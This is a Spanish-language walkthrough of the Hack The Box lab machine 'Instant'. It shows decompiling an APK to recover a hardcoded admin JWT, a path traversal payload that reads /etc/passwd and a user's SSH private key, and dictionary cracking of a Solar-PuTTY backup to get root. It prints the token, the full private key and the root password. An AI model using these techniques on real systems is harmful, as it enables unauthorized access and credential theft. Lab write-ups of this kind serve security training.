___
Tags: #HTB #instant #JWT #PathTraversal #LFI #jadx #Solar-PuTTY
___

# Instant

## Información General

**- Dificultad:** Medium <br>
**- Sistema operativo:** Linux <br>
**- Fecha de resolución:** 26/11/2026 <br>
**- Enlace:** [Instant](https://app.hackthebox.com/machines/Instant)

## Listado de Vulnerabilidades Identificadas

- **Credenciales y token JWT de administrador codificados en el APK (`AdminActivities`):** El archivo `instant.apk` expone un token JWT válido con rol `Admin` directamente en el código descompilado, permitiendo consultar el perfil administrativo y acceder a funciones privilegiadas de la API.

- **Exposición de documentación interactiva de API (Swagger / Flasgger):** El subdominio `swagger-ui.instant.htb` expone la interfaz interactiva de la API y facilita la ejecución directa de endpoints sensibles.

- **Path Traversal / Local File Inclusion (LFI) en `/api/v1/admin/read/log`:** El parámetro `log_file_name` no sanea adecuadamente las secuencias de navegación de directorios (`../`), permitiendo leer archivos arbitrarios del sistema como `/etc/passwd` y la clave privada SSH (`id_rsa`) del usuario `shirohige`.

- **Almacenamiento de respaldos cifrados con contraseña débil (`sessions-backup.dat` de Solar-PuTTY):** En `/opt/backups/Solar-PuTTY/` se encuentra un archivo de sesiones cifrado cuya contraseña maestra (`estrella`) se recupera rápidamente mediante ataque de diccionario con `rockyou.txt`, revelando en texto plano la credencial de `root`.
## Reconocimiento

**HTB** nos proporciona la ip de la máquina objetivo **10.129.231.155**

### Ping

Dependiendo del resultado podemos deducir si es una máquina linux o window, por ejemplo:

```
ping -c 1 10.129.231.155
```

<p align="center">
<img src="image/Instant ping.png" width="600" alt="Resultado de Nmap">
</p>

**Su ttl es 63. Por tanto, es Linux**

## Enumeración

### Escaneo de puertos abiertos

#### Escaneo de puerto TCP

El comando que uso con nmap es:

```
sudo nmap -p- --open -sS -sC -sV --min-rate 2000 -n -Pn 10.129.231.155
```

<p align="center">
<img src="image/Instant nmap.png" width="600" alt="Resultado de Nmap">
</p>

| Open port | Service | Version                                                       |
| --------- | ------- | ------------------------------------------------------------- |
| 22        | ssh     | OpenSSH 9.6p1 Ubuntu 3ubuntu13.5 (Ubuntu Linux; protocol 2.0) |
| 80        | http    | Apache httpd 2.4.58                                           |
### Website - 80

Para poder visualizar la pagina tendremos que registrar el nombre del dominio **instant.htb** en `/etc/hosts`

Esta página es para una aplicación de cambio de divisas.

<p align="center">
<img src="image/Instant bnakk.png" width="600" alt="Resultado de Nmap">
</p>

El enlace de contacto apunta a `support@instant.htb` . Todos los demás enlaces de la página permanecen en la página, excepto algunos que descargan `instant.apk`

Dado que no quiero cargar el `APK` en un dispositivo Android (emulado) como primer paso, decido utilizar [jadx](https://github.com/skylot/jadx) para ver el contenido. Después de cargar la aplicación, los archivos `dex` contenidos en el `Dalvik VM` se convierten a `jar` y luego se descompienden para obtener el código Java legible.

#### ¿Qué es jadx?

**jadx** es un descompilador de código abierto diseñado para convertir bytecode de Android (archivos `.dex`, `.apk`, `.aab`, `.jar` o `.class`) en código fuente Java legible, además de decodificar los recursos de la aplicación como el archivo `AndroidManifest.xml` y los layouts XML. Cuenta con una interfaz gráfica (`jadx-gui`) que facilita la navegación por paquetes, búsqueda de cadenas, referencias cruzadas y análisis de código ofuscado, así como una herramienta de línea de comandos (`jadx`) para automatizar la extracción completa del proyecto en auditorías de seguridad e ingeniería inversa de aplicaciones móviles.

```
sudo apt update && sudo apt install -y jadx

jadx --version
```

<p align="center">
<img src="image/Instant jadx.png" width="600" alt="Resultado de Nmap">
</p>

## Shell como shirohige

### jadx

El siguiente comando lanza la herramienta, y se carga el archivo **.apk**

```
jadx-gui
```

Incluye todas las bibliotecas importadas, así como el código fuente de la aplicación en `com/instantlabs.instant` . El código de la aplicación está dividido en diferentes actividades, que corresponden a las vistas de la aplicación. Un archivo en particular parece prometedor: `AdminActivities` .

La función `TestAdminAuthorization` llama al punto final `http://mywalletv1.instant.htb/api/v1/view/profile` con una cabecera codificada. Si esto sigue siendo válido, podría intentar acceder a la API con privilegios de administrador.

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6MSwicm9sZSI6IkFkbWluIiwid2FsSWQiOiJmMGVjYTZlNS03ODNhLTQ3MWQtOWQ4Zi0wMTYyY2JjOTAwZGIiLCJleHAiOjMzMjU5MzAzNjU2fQ.v0qyyAqDSgyoNFHU7MgRQcDA0Bw99_8AEXKGtWZ6rYA
```

<p align="center">
<img src="image/Instant jadx 1.png" width="600" alt="Resultado de Nmap">
</p>

A partir de la versión de Android 9, las conexiones claras (HTTP) están deshabilitadas de forma predeterminada y deben habilitarse explícitamente para cada dominio en `res/xml/network_security_config.xml` . En este lugar, puedo encontrar otro dominio, `swagger-ui.instant.htb` , que también agrego a mi archivo `hosts` .

<p align="center">
<img src="image/Instant network.png" width="600" alt="Resultado de Nmap">
</p>

### swagger-ui.instant.htb

Uno de los subdominios se centra en **Swagger** y, de hecho, expone una interfaz web interactiva para comunicarse con la API. Desde allí, puedo configurar el token de autenticación previamente encontrado utilizando la opción "Authorize", y luego llamar directamente a los diferentes puntos de acceso.

<p align="center">
<img src="image/Instant authorize.png" width="600" alt="Resultado de Nmap">
</p>

Llamar al punto final " `/api/v1/view/profile` " devuelve la información del usuario administrador, por lo que el token sigue siendo válido.

<p align="center">
<img src="image/Instant administrador prefile.png" width="600" alt="Resultado de Nmap">
</p>

#### LFI

Al revisar los puntos de acceso disponibles, encontramos algunos relacionados con los usuarios y las transacciones, pero también dos puntos de acceso para listar y visualizar los registros. Los registros suelen almacenarse en el disco, lo que abre varias posibilidades. Simplemente listar los registros disponibles devuelve un único archivo llamado `1.log` dentro de `/home/shirohige/logs/` .

<p align="center">
<img src="image/Instant logssss.png" width="600" alt="Resultado de Nmap">
</p>

Intentando leer el registro utilizando " `1.log` " como nombre de archivo, y esto funciona. "Este es un registro de prueba". A continuación, intentaré acceder a rutas de archivos fuera de ese directorio, y esto también funciona con " `../../../../etc/passwd` ".

<p align="center">
<img src="image/Instant etcpassswd.png" width="600" alt="Resultado de Nmap">
</p>

Dado que el archivo de registro se almacena en el directorio de inicio del usuario `shirohige` , es seguro asumir que la aplicación está funcionando en ese contexto. Luego, verifico las claves SSH. Puedo intentar leer el archivo `../../../../home/shirohige/.ssh/id_rsa`

<p align="center">
<img src="image/Instant odrsaaa.png" width="600" alt="Resultado de Nmap">
</p>

#### Shell

Le pidp a la IA que me arregle el idrsa y se queda así:

```
-----BEGIN OPENSSH PRIVATE KEY-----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
-----END OPENSSH PRIVATE KEY-----
```

Se le da permiso de usuario al archivo **id_rsa** y accedemos al ssh:

```
ssh -i id_rsa shirohige@instant.htb 
```

<p align="center">
<img src="image/Instant flag user.png" width="600" alt="Resultado de Nmap">
</p>

## Shell como root

### Enumeración

Existen tres "sitios" en el directorio `/etc/apache2/sites-enabled` , donde: `000-default.conf` gestiona la reescritura de los hosts no definidos a `instant.htb` , y aloja la página HTML estática de `/var/www/html` .

<p align="center">
<img src="image/Instant 000-default.conf.png" width="600" alt="Resultado de Nmap">
</p>

`instant-app.conf` Envía la API a través del puerto 8888:

<p align="center">
<img src="image/Instant instantappconf.png" width="600" alt="Resultado de Nmap">
</p>

`swagger-ui.conf` redirige el dominio de Swagger al puerto 8808:

<p align="center">
<img src="image/Instant swagger.png" width="600" alt="Resultado de Nmap">
</p>

En `/home/shirohige/projects/mywallet/Instant-Api/mywallet` contiene una base de datos para almacenar la información. Traslado la base de datos SQLite3 `instant.db` a la subcarpeta `instance` en mi máquina, 

```
scp -i id_rsa shirohige@instant.htb:~/projects/mywallet/Instant-Api/mywallet/instance/instant.db .

file instant.db 
```

<p align="center">
<img src="image/Instant bddd instasadasda.png" width="600" alt="Resultado de Nmap">
</p>

El sistema carece de las herramientas necesarias para examinar el archivo. La base de datos contiene 3 tablas, siendo la tercera ( `wallet_users` ) la más interesante, ya que almacena los hashes de las contraseñas de dos usuarios.

```
sqlite3 instant.db

.tables

select * from wallet_users ;
```

<p align="center">
<img src="image/Instant bbdd sqlite3.png" width="600" alt="Resultado de Nmap">
</p>

Al final me doy cuenta que esta bbdd es un agujero de conejo y esta para despistar.

Dentro de `/opt/backups/Solar-PuTTY/` , encuentro un archivo llamado `sessions-backup.dat` . Según el nombre de la carpeta, pertenece a Solar-PuTTy, y parece existir una forma de descifrar el archivo de sesión con **SolarPuttyDecrypt**. El repositorio incluye una versión compilada de la herramienta, pero aunque funciona en Windows, no puede descifrar los datos debido a la falta de una contraseña.

Me traigo el archivo **sessions-backup.dat**  a mi kali:

```
scp -i id_rsa shirohige@instant.htb:/opt/backups/Solar-PuTTY/sessions-backup.dat .

file sessions-backup.dat 
```

<p align="center">
<img src="image/Instant ojitoadsasd.png" width="600" alt="Resultado de Nmap">
</p>

Es un archivo de texto. Parece ser código base64, pero al decodificar solo se obtienen datos codificados o encriptados.

```
cat sessions-backup.dat

ZJlEkpkqLgj2PlzCyLk4gtCfsGO2CMirJoxxdpclYTlEshKzJwjMCwhDGZzNRr0fNJMlLWfpbdO7l2fEbSl/OzVAmNq0YO94RBxg9p4pwb4upKiVBhRY22HIZFzy6bMUw363zx6lxM4i9kvOB0bNd/4PXn3j3wVMVzpNxuKuSJOvv0fzY/ZjendafYt1Tz1VHbH4aHc8LQvRfW6Rn+5uTQEXyp4jE+ad4DuQk2fbm9oCSIbRO3/OKHKXvpO5Gy7db1njW44Ij44xDgcIlmNNm0m4NIo1Mb/2ZBHw/MsFFoq/TGetjzBZQQ/rM7YQI81SNu9z9VVMe1k7q6rDvpz1Ia7JSe6fRsBugW9D8GomWJNnTst7WUvqwzm29dmj7JQwp+OUpoi/j/HONIn4NenBqPn8kYViYBecNk19Leyg6pUh5RwQw8Bq+6/OHfG8xzbv0NnRxtiaK10KYh++n/Y3kC3t+Im/EWF7sQe/syt6U9q2Igq0qXJBF45Ox6XDu0KmfuAXzKBspkEMHP5MyddIz2eQQxzBznsgmXT1fQQHyB7RDnGUgpfvtCZS8oyVvrrqOyzOYl8f/Ct8iGbv/WO/SOfFqSvPQGBZnqC8Id/enZ1DRp02UdefqBejLW9JvV8gTFj94MZpcCb9H+eqj1FirFyp8w03VHFbcGdP+u915CxGAowDglI0UR3aSgJ1XIz9eT1WdS6EGCovk3na0KCz8ziYMBEl+yvDyIbDvBqmga1F+c2LwnAnVHkFeXVua70A4wtk7R3jn8+7h+3Evjc1vbgmnRjIp2sVxnHfUpLSEq4oGp3QK+AgrWXzfky7CaEEEUqpRB6knL8rZCx+Bvw5uw9u81PAkaI9SlY+60mMflf2r6cGbZsfoHCeDLdBSrRdyGVvAP4oY0LAAvLIlFZEqcuiYUZAEgXgUpTi7UvMVKkHRrjfIKLw0NUQsVY4LVRaa3rOAqUDSiOYn9F+Fau2mpfa3c2BZlBqTfL9YbMQhaaWz6VfzcSEbNTiBsWTTQuWRQpcPmNnoFN2VsqZD7d4ukhtakDHGvnvgr2TpcwiaQjHSwcMUFUawf0Oo2+yV3lwsBIUWvhQw2g=           
```

### SolarPutty

**SolarPuTTY** es una herramienta de gestión de sesiones remotas de **SolarWinds**, un software de gestión ampliamente utilizado en empresas. Es una herramienta de Windows para gestionar las conexiones a servidores y dispositivos dentro de una empresa.

voidsec tiene algunas investigaciones sobre cómo descifrar y recuperar credenciales de texto plano de los archivos de sesión de SolarPuTTY, lo cual es lo que tengo ahora. Existe una herramienta llamada SolarPuttyDecrypt que tomará la contraseña y generará las credenciales a partir del archivo de sesión. Es un proyecto en C# con una versión EXE.

### Conseguir la contraseña de root

Al comenzar con **Instant**, utilicé **SolarPuttyCracker** tanto porque está escrito en Python, como por su capacidad para manejar la lista de palabras. Clonaré el repositorio y crearé un entorno virtual para las dependencias de Python:

```
git clone https://github.com/ItsWatchMakerr/SolarPuttyCracker.git

cd SolarPuttyCracker/

python -m venv venv

source venv/bin/activate

pip install -r requirements.txt
```

<p align="center">
<img src="image/Instant pipinstall.png" width="600" alt="Resultado de Nmap">
</p>

Al ejecutar esto con `rockyou.txt` , el programa descifra la contraseña y el archivo en menos de dos segundos.

```
time python SolarPuttyCracker.py /home/dani/Escritorio/CWES/insta/sessions-backup.dat -w /usr/share/wordlists/rockyou.txt
```

<p align="center">
<img src="image/Instant descruiosad.png" width="600" alt="Resultado de Nmap">
</p>

Se consegui la contraseña de root

<p align="center">
<img src="image/Instant root password.png" width="600" alt="Resultado de Nmap">
</p>

A continuación, en la shell de instant se escribe `su -` y luego la contraseña `12**24nzC!r0c%q12`

<p align="center">
<img src="image/Instant root paswddasd.png" width="600" alt="Resultado de Nmap">
</p>

## Conclusión

En la máquina **Instant**, el acceso inicial se obtuvo descompilando el APK distribuido en la web para extraer un JWT de administrador y aprovechar una vulnerabilidad de _Path Traversal_ en el endpoint de lectura de logs de Swagger para leer la clave privada SSH de `shirohige`, mientras que la escalada de privilegios a `root` se logró descifrando mediante diccionario (`rockyou.txt`) el respaldo de sesiones de Solar-PuTTY (`sessions-backup.dat`) almacenado en `/opt/backups/Solar-PuTTY/`.